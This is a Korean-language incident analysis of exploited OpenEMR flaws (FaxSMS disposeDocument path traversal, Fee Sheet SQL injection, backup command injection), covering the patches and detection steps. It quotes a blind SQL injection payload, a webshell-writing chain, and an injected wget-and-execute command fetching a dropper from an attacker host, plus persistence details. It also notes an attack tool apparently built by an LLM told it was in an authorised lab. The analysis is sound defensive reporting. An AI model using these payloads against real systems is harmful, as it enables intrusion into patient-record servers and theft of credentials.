---
title: "[침해 분석] 4분 만에 웹셸 — OpenEMR disposeDocument의 file_path 하나"
seo_title: "OpenEMR disposeDocument RCE — 자격증명에서 웹셸까지 4분"
slug: openemr-dispose-document-rce-under-siege
date: "2026-12-06"
time: "09:22"
category: "침해 분석"
tags: ["OpenEMR", "CVE-2026-124450", "CVE-2026-124490", "CVE-2026-124469", "CVE-2026-126443", "FaxSMS", "CWE-73", "CWE-89", "의료 보안", "웹셸"]
thumbnail: /assets/images/thumb_openemr_dispose.png
summary: "11월 8일 OpenEMR에 100건 넘는 CVE가 한꺼번에 공개됐고, 다음 날 VulnCheck 허니팟에 첫 공격이 들어왔다. 12개 IP가 8개 CVE로 1,053번을 두드렸고, 한 공격자는 sqlconf.php의 DB 자격증명을 읽고 웹셸을 심고 HTTP로 검증하기까지 4분을 썼다. 정작 수정 코드는 8월 18일 나온 8.3.0에 이미 들어 있었다. FaxSMS 모듈의 disposeDocument가 file_path를 어떻게 받아 썼는지, 패치 커밋이 실제로 무엇을 막았는지, 그리고 지금 서버에서 무엇을 봐야 하는지를 1차 코드와 원문 요청으로 정리한다."
author: "김도현"
---

11월 8일, OpenEMR에 100건이 넘는 CVE가 한꺼번에 쏟아졌다. OpenEMR은 10만 곳 남짓의 의료기관이 2억 명 이상의 환자 기록을 다루는 데 쓰는 오픈소스 전자의무기록(EHR)이다. CVE를 발행한 곳은 VulnCheck의 CNA였고, 배치는 두 번이었다. 11월 8일과 11월 13일.

다음 날, VulnCheck의 허니팟 첫 공격이 들어왔다. 스페인·이탈리아·캐나다·일본·호주·영국·브라질 7개국에 떠 있던, 실제로 취약한 OpenEMR 컨테이너들이었다. 11월 9일부터 11월 27일까지 12개 IP가 8개 CVE로 1,053번을 두드렸다. 그중 가장 빠른 공격자는 데이터베이스 자격증명을 읽고, PHP 웹셸을 쓰고, HTTP로 실행 여부까지 확인하는 데 4분을 썼다. VulnCheck는 12월 4일 「OpenEMR Electronic Health Record Platform Under Siege」로 이 기록을 공개했다.

이 사건에서 눈에 걸리는 건 공격 속도보다 그 앞의 시간이다. 6개 CVE의 수정 코드는 2026년 8월 16일 `Merge commit from fork`로 병합됐고, 8월 18일 릴리스된 **8.3.0**에 들어갔다. 악용이 관측된 시점(11월 9일)과 약 12주 차이다. 이 글은 공격자가 어떻게 4분 만에 끝내는지가 아니라, 왜 그 4분이 가능했는지를 코드로 따라간다.

## 1. 확인된 것과 확인되지 않은 것

| 항목 | 상태 |
| :--- | :--- |
| 영향 제품 | **확인** — OpenEMR. FaxSMS 모듈(구 oe-module-faxsms), Fee Sheet, `dynamic_finder_ajax.php`, 백업 기능 |
| 취약 버전 | **확인** — 6건은 8.3.0 미만, `CVE-2026-126443`은 8.5.0 미만, 오래된 2건은 각각 7.0.4·8.0.0.2 미만 |
| 수정 버전 | **확인** — 8.3.0(2026-08-18), 8.5.0(2026-10-27). 12월 6일 현재 최신 릴리스는 8.5.0 |
| 실제 악용 | **확인** — VulnCheck 허니팟, 11월 9일~27일 1,053건·12개 IP. 허니팟 기준이며 실제 피해 기관 수는 비공개 |
| 심각도 | **확인** — `CVE-2026-124450`·`CVE-2026-124469` NVD CVSS 3.1 9.9. 8건 전체는 아래 표 |
| CISA KEV | **미등재** — 12월 6일 확인한 카탈로그 1,814건에 OpenEMR 항목이 없다. VulnCheck KEV에는 자동 등재 |
| 침해 지표 | **확인** — IP 12개, 임플란트 드로퍼 SHA-256, C2 도메인 4개, 지속성 아티팩트 목록 공개 |
| 실제 피해 범위 | **미공개** — 어떤 기관이 뚫렸는지, 환자 데이터가 나갔는지에 대한 공개 자료 없음 |
| 취약점 상세 PoC | **부분 공개** — 사용된 HTTP 요청 원문 일부와 SQLi 페이로드가 블로그에 실렸다. CVE별 전체 재현 절차는 없음 |

같은 날 보안 매체들은 Veeam Service Provider Console 2건(`CVE-2026-58072`·`58073`)도 함께 묶어 보도했다. 이 글은 코드 대조가 가능한 OpenEMR만 다룬다.

### 이번에 악용된 8건

| CVE | 위치 | 유형 | CVSS 3.1 | 관측 횟수 |
| :--- | :--- | :--- | :--- | :--- |
| `CVE-2026-124469` | Fee Sheet 약품 재고 조회 (`DrugSalesService::sellDrug`) | SQL 주입 | 9.9 | 594 |
| `CVE-2026-124450` | FaxSMS `disposeDocument` | 인가 결함 + 경로 순회 (임의 파일 읽기/쓰기) | 9.9 | 168 |
| `CVE-2026-124490` | RingCentral `RCFaxClient::disposeDocument` | 경로 순회 | 9.1 | 105 |
| `CVE-2026-124446` | `RCFaxClient`·`SignalWireClient::disposeDocument` | 경로 순회 | 8.8 | 87 |
| `CVE-2026-24849` | `EtherFaxActions::disposeDocument` (2026-02 발행) | 임의 파일 읽기 | 9.9 | 56 |
| `CVE-2026-126443` | `dynamic_finder_ajax.php` | 인가 누락 (환자 demographics 열람) | 6.5 | 36 |
| `CVE-2026-32238` | 백업 기능 (2026-03 발행) | 명령 주입 | 9.1 | 6 |
| `CVE-2026-124488` | `load_form.php` | 인가 우회 (진료 기록 열람·변조) | 8.1 | 1 |

CVSS는 NVD 기준이고, `9.9`가 두 건인 이유는 벡터가 `S:C`(범위 변경)이기 때문이다. `CVE-2026-124450`의 벡터는 `AV:N/AC:L/PR:L/UI:N/S:C/C:H/I:H/A:L`이다. 낮은 권한의 인증 사용자 하나로 웹 서버 권한 전체가 넘어간다는 뜻이다.

## 2. 같은 메서드, 사본 세 개, 가드 하나

FaxSMS 모듈은 팩스·SMS 업체별 클라이언트를 하나의 디스패처 뒤에 두는 구조다. `index.php`가 `AppDispatch`를 띄우고, 디스패처가 액션 이름을 클라이언트 메서드로 넘긴다. `disposeDocument`는 그중 하나로, 팩스 문서를 임시 경로에 스테이징하거나(`action=setup`) 브라우저로 내려보내는(`action=download`) 역할을 한다.

취약했던 8.2.0의 `RCFaxClient::disposeDocument()`는 이랬다.

```php
public function disposeDocument(): string
{
    $response = ['success' => false, 'message' => '', 'url' => ''];
    $where = $this->getRequest('file_path') ?? $this->getSession('where');

    if (empty($where)) {
        die(xlt('Problem with download. Use browser back button'));
    }

    $content = $this->getRequest('content', '');
    $action = $this->getRequest('action');

    if ($action == 'download') {
        $this->sendFile($where);
        sleep(2);
        unlink($where);
        exit;
    }

    if (!empty($content) && $action == 'setup') {
        $decodedContent = base64_decode((string)$content);
        if (file_put_contents($where, $this->crypto->encryptForFilesystem($decodedContent)) !== false) {
            $response['success'] = true;
            $response['url'] = $where;
        }
    } elseif ($action == 'setup') {
        $response['success'] = true;
        $response['url'] = $where;
    }

    return json_encode($response);
}
```

`file_path`는 요청에서 그대로 온다. 문자열 검사도, 기준 디렉터리 대조도, 문서 단위 권한 확인도 없다. 요청을 보낸 사람이 모듈 ACL만 통과하면, 그 뒤의 파일 경로는 전부 웹 서버 프로세스의 권한으로 처리된다. `action=download`는 임의 파일 읽기, `action=setup`은 `base64_decode`한 바이트를 임의 경로에 임의 확장자로 쓰는 권한이 된다.

여기서 왜 "모듈 ACL을 통과한 사람"이 문제가 되는지가 이 사건의 성격을 정한다. FaxSMS 모듈의 진입점에는 세션 인증과 모듈 단위 ACL, 그리고 상태 변경 액션에 대한 CSRF 토큰 검사가 붙어 있었다. **없었던 것은 문서 권한이다.** 팩스 문서는 환자 문서(`patients/docs`)에 속하는데, `disposeDocument`는 그 권한을 묻지 않았다. 접수 직원 계정 하나로 진료 기록 전체가 담긴 데이터베이스의 접속 정보까지 닿는 경로가 열려 있었던 셈이다.

사본이 문제를 키웠다. 같은 기능이 업체별 클라이언트마다 복사본으로 존재했고, 2026년 2월의 `CVE-2026-24849`(EtherFax 쪽 임의 파일 읽기)를 7.0.4에서 고칠 때 수정은 EtherFax 사본에만 들어갔다. RingCentral과 SignalWire 사본은 그대로 남았다. 8개월 뒤, VulnCheck의 CNA가 그 남은 사본들에 각각 번호를 붙여 100건 묶음에 넣었다. `CVE-2026-124446`, `CVE-2026-124490`, `CVE-2026-124450`이 그것이다. 같은 결함이 파일마다 다른 CVE가 된 이유가 여기에 있다.

## 3. Fee Sheet의 ORDER BY — 594번 쓰인 구멍

가장 많이 두드려진 건 파일이 아니라 쿼리였다. Fee Sheet에서 약품을 판매 라인으로 추가하면, 재고가 있는 로트를 찾는 조회가 `DrugSalesService::sellDrug()`에서 돈다. 그 조회는 "사용자의 기본 창고 로트를 먼저" 정렬하기 위해 창고 값을 `ORDER BY`에 끼워 넣었다.

```php
// If the user has a default warehouse, sort those lots first.
$orderby = ($default_warehouse === '') ?
    "" : "di.warehouse_id != '$default_warehouse', ";
$orderby .= "lo.seq, di.expiration, di.lot_number, di.inventory_id";
...
$query .= "ORDER BY $orderby";
$res = QueryUtils::sqlStatementThrowException($query, $sqlarr);
```

이 파일의 다른 바인딩은 멀쩡하다. `WHERE` 절 값들은 `?` 자리표시자와 `$sqlarr`로 넘어간다. 문제는 정렬 절이었다. 컬럼 이름과 방향이 들어가는 자리라 자리표시자를 쓰기 어렵고, 그래서 문자열 보간이 남았다. 값은 Fee Sheet의 POST에서 온다. `interface/forms/fee_sheet/new.php`는 라인별 창고 셀렉트를 `prod[$lino][warehouse]`로 만들고, 저장 시 `$_POST['default_warehouse']`를 폼 객체의 `save()`로 넘긴다.

공격자가 넣은 값은 이랬다.

```text
prod[0][warehouse]=' , (SELECT IF((ASCII(SUBSTRING((SELECT VERSION()),2,1)) > 63),SLEEP(4.0),0) FROM information_schema.tables LIMIT 1) LIMIT 1 -- -
```

앞의 작은따옴표 하나가 문자열 리터럴을 닫고, `-- -`가 뒤의 정렬 항목을 주석으로 삼킨다. 남는 건 4초를 재우거나 재우지 않는 조건 하나다. 응답 시간을 재면 한 번에 1비트씩 읽을 수 있는 시간 기반 블라인드 오라클이 된다. VulnCheck가 잡은 594건은 이 방식으로 MySQL `VERSION()`, `DATABASE()` 이름, 그리고 `users_secure` 테이블 — 사용자명과 bcrypt 해시가 든 자격증명 테이블 — 을 훑었다.

## 4. 4분짜리 체인

11월 10일, 스웨덴 오라클 클라우드의 `79.76.51[.]56`이 남긴 4분은 이렇게 구성된다.

1. `sqlconf.php`를 세 가지 설치 경로로 차례로 읽는다. `/var/www/html/openemr/sites/default/sqlconf.php`, `/var/www/openemr/...`, `/var/www/localhost/htdocs/openemr/...` 순서다. 이 파일에는 MySQL 호스트·DB명·사용자·비밀번호가 평문으로 들어 있다. 하나만 맞으면 다음 단계로 간다.
2. `action=setup`에 base64로 인코딩한 PHP 한 줄을 실어 `interface/xv_345b85ce.php`로 쓴다. 디코드하면 `<?php echo "XVOK".(7*7); ?>`다. 실행되면 `XVOK49`가 찍힌다.
3. 같은 `file_path`로 파일을 다시 읽어, 방금 쓴 내용이 디스크에 있는지 확인한다.
4. 같은 페이로드를 `sites/default/documents/`, `sites/default/edi/`, `/tmp/`에 반복해 쓰고 각각 검증한다.

자격증명 탈취, 웹셸 배치, 실행 확인이 4분 안에 끝난다. 11월 13일에는 스위스 Private Layer의 `179.43.189[.]122`가 더 나아갔다. 명령 실행이 붙은 셸을 Smarty 템플릿 캐시에 `acl_admin.tpl.php`라는 이름으로 심었다. 컴파일된 템플릿이 모여 있는 디렉터리라 파일 목록에서 튀지 않는다.

여기서 짚어 둘 것이 하나 있다. `setup` 분기는 쓴 내용을 `encryptForFilesystem()`으로 감싼다. 그런데 이 함수는 무조건 암호화하지 않는다.

```php
public function encryptForFilesystem(?string $value): string
{
    if ($value === null || $value === '') {
        return '';
    }
    if (!$this->shouldEncryptForFilesystem) {
        return $value;
    }
    return $this->encryptStandard($value, keySource: KeySource::Database);
}
```

파일 시스템 암호화가 설정되지 않은 인스턴스에서는 바이트가 그대로 통과한다. PHP 코드를 쓰면 PHP 코드가 디스크에 남는다. 저장 시 암호화라는 층은 "켜져 있으면" 동작하는 방어이고, VulnCheck의 카나리들에서는 그 층이 작동하지 않았다. 남의 시스템에서도 그렇다는 뜻은 아니지만, 이 계층을 웹셸 방어로 계산해서는 안 된다는 뜻은 된다.

남은 캠페인도 도구의 성격을 잘 보여준다. SQLi로 로그인할 때 이들은 `/interface/main/main_screen.php`에 기본 자격증명 `admin:pass`를 넣었다. 그리고 대부분의 요청에 `OpenEMR-CVE-2026-124469-PoC/1.0 (authorised-lab)`이라는 User-Agent를 달았다. 스스로 "승인된 랩 실습"이라고 믿는 LLM이 만든 도구였을 것이라고 VulnCheck는 적었다. 허니팟을 상대로는 그 문장이 맞았을지 몰라도, 실제 의료기관에서는 아니었다.

명령 주입(`CVE-2026-32238`)은 6건뿐이었지만 내용은 가장 무거웠다. 같은 스위스 IP가 백업 기능의 입력에 `a'; { id; uname -a; ... } > /tmp/openemr_config.sql 2>&1; #`를 넣어 시스템을 훑고, 이어서 `wget -qO/tmp/p http://179.43.189[.]122/dl/pb_182930.sh; setsid sh /tmp/p ...`로 드로퍼를 내려받아 실행했다. `wget`이 없으면 `curl`로 넘어간다.

받아낸 드로퍼(`pb_182930.sh`, SHA-256 `a1ce8b2d203e2b7add4ccc19f2eb835107df5acfbca87cf1a63569d4e0de3f0d`)는 원샷 익스플로잇이 아니다. CPU 아키텍처(amd64·arm64·i386·arm·mips·mipsle)를 판별해 맞는 `pwnbeacon` 바이너리를 받고, curl·wget·busybox wget·python3·python2·`openssl s_client`까지 6가지 다운로드 경로를 순서대로 시도한다. 300초마다 C2에 접속하고, 지속성은 systemd 서비스(`systemd-cache.service`, `Restart=always`), `@reboot` 크론과 10분 생존 확인, `/etc/profile.d/sysd-cache.sh`, `~/.bashrc`·`~/.profile`, XDG 자동 시작까지 다섯 겹이다. root면 ed25519 공개키 `crawler-fleet`을 `authorized_keys`에 덧붙여 비콘과 무관한 SSH 접근을 확보한다. 스크립트 주석에는 "~350 zombies on old hosts"라는 문장이 남아 있었다.

### 침해 지표

| 지표 | 유형 | 비고 |
| :--- | :--- | :--- |
| `179.43.189[.]122` | IP | CH, Private Layer. SQLi·명령 주입·웹셸 |
| `79.76.51[.]56` | IP | SE, Oracle Cloud. 4분 체인 |
| `144.31.231[.]56` | IP | 2차 C2·다운로드 서버 |
| `23.132.164[.]35` / `5.188.206[.]226` / `78.128.113[.]10` | IP | DE·BG |
| `114.12.19[.]232` / `103.160.213[.]217` / `103.76.149[.]104` / `36.69.158[.]169` | IP | ID |
| `123.52.228[.]48` / `74.208.19[.]100` / `130.12.182[.]154` | IP | CN·US·SI |
| `a1ce8b2d203e2b7add4ccc19f2eb835107df5acfbca87cf1a63569d4e0de3f0d` | SHA-256 | `pb_182930.sh` 드로퍼 |
| `clarity-ms-analytics[.]com` | 도메인 | MS Clarity 위장 C2 |
| `wpengine-myloenergy[.]com` / `-parlaclinic[.]com` / `-gastro[.]org` | 도메인 | WPEngine 위장 C2 |
| `xv_*.php`, `probe.php`, 캐시 내 `acl_admin.tpl.php` | 파일명 | 웹셸·검증 파일 |
| `systemd-cache.service`, `/etc/profile.d/sysd-cache.sh` | 호스트 | 지속성 |
| `crawler-fleet` | SSH 키 | `authorized_keys` 추가 |

## 5. 패치가 실제로 세운 벽

8.3.0의 수정은 `disposeDocument()`를 벤더별로 고치는 대신 하나로 합치는 쪽이었다. 커밋 `069c4a7f52`는 새 트레이트 `FaxDocumentDisposalTrait.php`(262줄)를 만들고, `EtherFaxActions.php`에서 178줄, `RCFaxClient.php`에서 70줄, `SignalWireClient.php`에서 67줄을 걷어냈다. 사본을 없애면 "한 사본만 고쳐지고 나머지가 남는" 8개월짜리 실수가 구조적으로 불가능해진다.

새 구현은 파일 시스템에 닿기 전에 세 개의 문을 세운다. 첫째, 문서 권한이다.

```php
protected function authorizeDocumentAccess(): bool
{
    return AclMain::aclCheckCore('patients', 'docs');
}
```

둘째, 경로 봉쇄다. `normalizePath()`가 `..` 세그먼트를 스택에서 팝해 경로를 정규화하고, `isPathAllowed()`가 `realpath()` 결과를 기준 디렉터리와 비교한다. 비교는 구분자 경계를 포함한다. `pathWithinRoot()`가 `$path === $root`이거나 `$root . DIRECTORY_SEPARATOR`로 시작하는지만 통과시키므로, `<root>_evil`처럼 접두사만 같은 형제 디렉터리는 걸러진다. 아직 없는 파일은 상위 디렉터리를 해석해 판정한다.

셋째, 쓰기 내용 제한이다. 확장자는 `pdf`·`tif`·`tiff`·`txt`만 허용하고, 디코드한 바이트에 `<?php`·`<?=`·`<script`가 있으면 거부한다. 통과한 경우에도 `tempnam()`으로 임시 파일에 쓴 뒤 `rename()`으로 원자적으로 교체하고 권한을 `0660`으로 낮춘다. 다운로드 분기는 기준 디렉터리 안의 실제 파일만 `sendFile()`로 넘기고, 그 함수가 복호화한 바이트를 스트리밍한 뒤 원본을 지운다.

같은 커밋에 367줄짜리 회귀 테스트가 붙었다. `FaxDisposeDocumentContainmentTest`가 확인하는 항목이 곧 공격 표면의 목록이다.

| 테스트 | 막는 것 |
| :--- | :--- |
| `testDownloadOutsideBaseDirIsBlockedBeforeStreaming` | 기준 밖 파일 읽기. `sendFile` 호출 0회를 단언 |
| `testSetupWriteTraversalIsRejected` | `..` 순회로 기준 밖에 쓰기 |
| `testSetupWriteRejectsDisallowedExtension` | `.php` 등 비허용 확장자 |
| `testSetupWriteRejectsExecutableContent` | 확장자를 속여도 PHP 태그가 있으면 거부 |
| `testUnauthorizedCallerIsRejectedWithoutFilesystemAccess` | 문서 권한 없는 호출 |

SQL 주입 쪽은 커밋 `31e13ee2d9`에서 한 줄이 바뀐다.

```php
$orderby = ($default_warehouse === '') ?
    "" : "di.warehouse_id != ?, ";
$orderby .= "lo.seq, di.expiration, di.lot_number, di.inventory_id";
...
$query .= "ORDER BY $orderby";
if ($default_warehouse !== '') {
    $sqlarr[] = $default_warehouse;
}
```

`warehouse_id`가 `'onsite'` 같은 varchar라서 정수 캐스팅으로는 해결되지 않는다. 값은 값대로 바인딩하고, 자리표시자는 `WHERE` 조건 뒤에 붙여 파라미터 순서를 맞췄다. 같은 커밋은 `fee_sheet/new.php`에 CSRF 토큰 검사도 추가했다. 저장·재개 같은 상태 변경 POST에 토큰을 요구하므로, 로그인한 직원의 브라우저를 이용해 주입 POST를 쏘는 우회로도 함께 닫힌다.

버전별로 어디까지 덮이는지는 이렇게 갈린다.

| 대상 | 수정 버전 | 비고 |
| :--- | :--- | :--- |
| `CVE-2026-124450`·`124446`·`124469`·`124488`·`124490` | **8.3.0** (2026-08-18) | FaxSMS 통합·SQLi 바인딩 |
| `CVE-2026-126443` | **8.5.0** (2026-10-27) | `dynamic_finder_ajax.php` 인가 |
| `CVE-2026-24849` | 7.0.4 | EtherFax 사본만 |
| `CVE-2026-32238` | 8.0.0.2 | 백업 기능 |

즉 8.3.0이나 8.4.x에 머문 인스턴스는 이번 캠페인의 6건 중 최대 5건까지는 이미 막혀 있지만, `dynamic_finder_ajax.php` 건은 열려 있다. 12월 6일 현재 최신은 8.5.0이고, 8.5.0이 이 묶음 전체를 덮는 유일한 버전이다.

## 6. 운영 중인 인스턴스에서 지금 볼 것

CISA KEV에 없다는 사실은 실무에서 꽤 크게 작용한다. 패치 우선순위를 KEV 등재 여부로 정하는 조직이라면, 이 8건은 12월 6일 현재 목록에 뜨지 않는다. VulnCheck가 별도 KEV를 운영하는 이유가 이 지점이다. 판단 근거를 하나의 목록에 두고 있다면, 최소한 이 사안은 그 목록 밖에서 벌어지고 있다는 것을 알고 있어야 한다.

**노출부터 줄인다.** FaxSMS 인터페이스(`/interface/modules/custom_modules/oe-module-faxsms/`)와 Fee Sheet는 내부 직원망에서만 닿아야 한다. 인터넷에 열린 OpenEMR은 이번 사건의 조건과 정확히 같다. 환자 포털과 직원용 인터페이스를 같은 호스트에 두고 있다면 네트워크 규칙으로 분리한다.

**로그에서 흔적을 찾는다.** 웹 액세스 로그에서 이 조합을 본다.

```text
disposeDocument + file_path=
disposeDocument + action=setup
file_path=/var/www/... /sites/default/sqlconf.php
file_path=../../../
```

`sqlconf.php`를 여러 설치 경로로 연속 요청하는 패턴은 4분 체인의 1단계다. User-Agent `OpenEMR-CVE-2026-124469-PoC/1.0`, `artex-auth-pentest` 계열 문자열도 함께 본다. 11월 17일 하루에 637건이 몰린 것처럼, 캠페인은 짧은 시간에 집중된다.

**파일과 호스트를 대조한다.** 웹 루트 아래 `xv_*.php`, `probe.php`, Smarty 캐시의 `acl_admin.tpl.php`, `/tmp/.p.sh`, `/tmp/p`, `/tmp/xv_*.txt`가 있는지 확인한다. 호스트에서는 `systemd-cache.service`, `/etc/profile.d/sysd-cache.sh`, `@reboot` 크론과 `*/10` 생존 크론, `~/.bashrc`·`~/.profile` 끝줄, `~/.config/autostart` 항목, `authorized_keys`의 `crawler-fleet`를 본다. 웹셸이 확인되면 `sqlconf.php`가 읽혔는지도 같이 봐야 한다. 읽혔으면 DB 계정과 OpenEMR 관리자 자격증명, `users_secure`의 해시 전부를 노출로 가정하고 로테이션한다.

**패치가 어렵다면.** `disposeDocument` 경로를 리버스 프록시에서 403으로 막는 것이 가장 좁은 완화다. 모듈을 쓰지 않는 기관이라면 모듈 자체를 비활성화하는 편이 낫다. 다만 SQL 주입은 Fee Sheet 정상 기능 안에 있으므로 경로 차단으로 덮이지 않는다. Fee Sheet 권한을 실제로 필요한 역할로 좁히고, 그 경로의 POST를 감시하는 것이 임시 조치의 한계선이다. 결국 8.5.0으로 올리는 것이 이 묶음을 한 번에 닫는 유일한 방법이다.
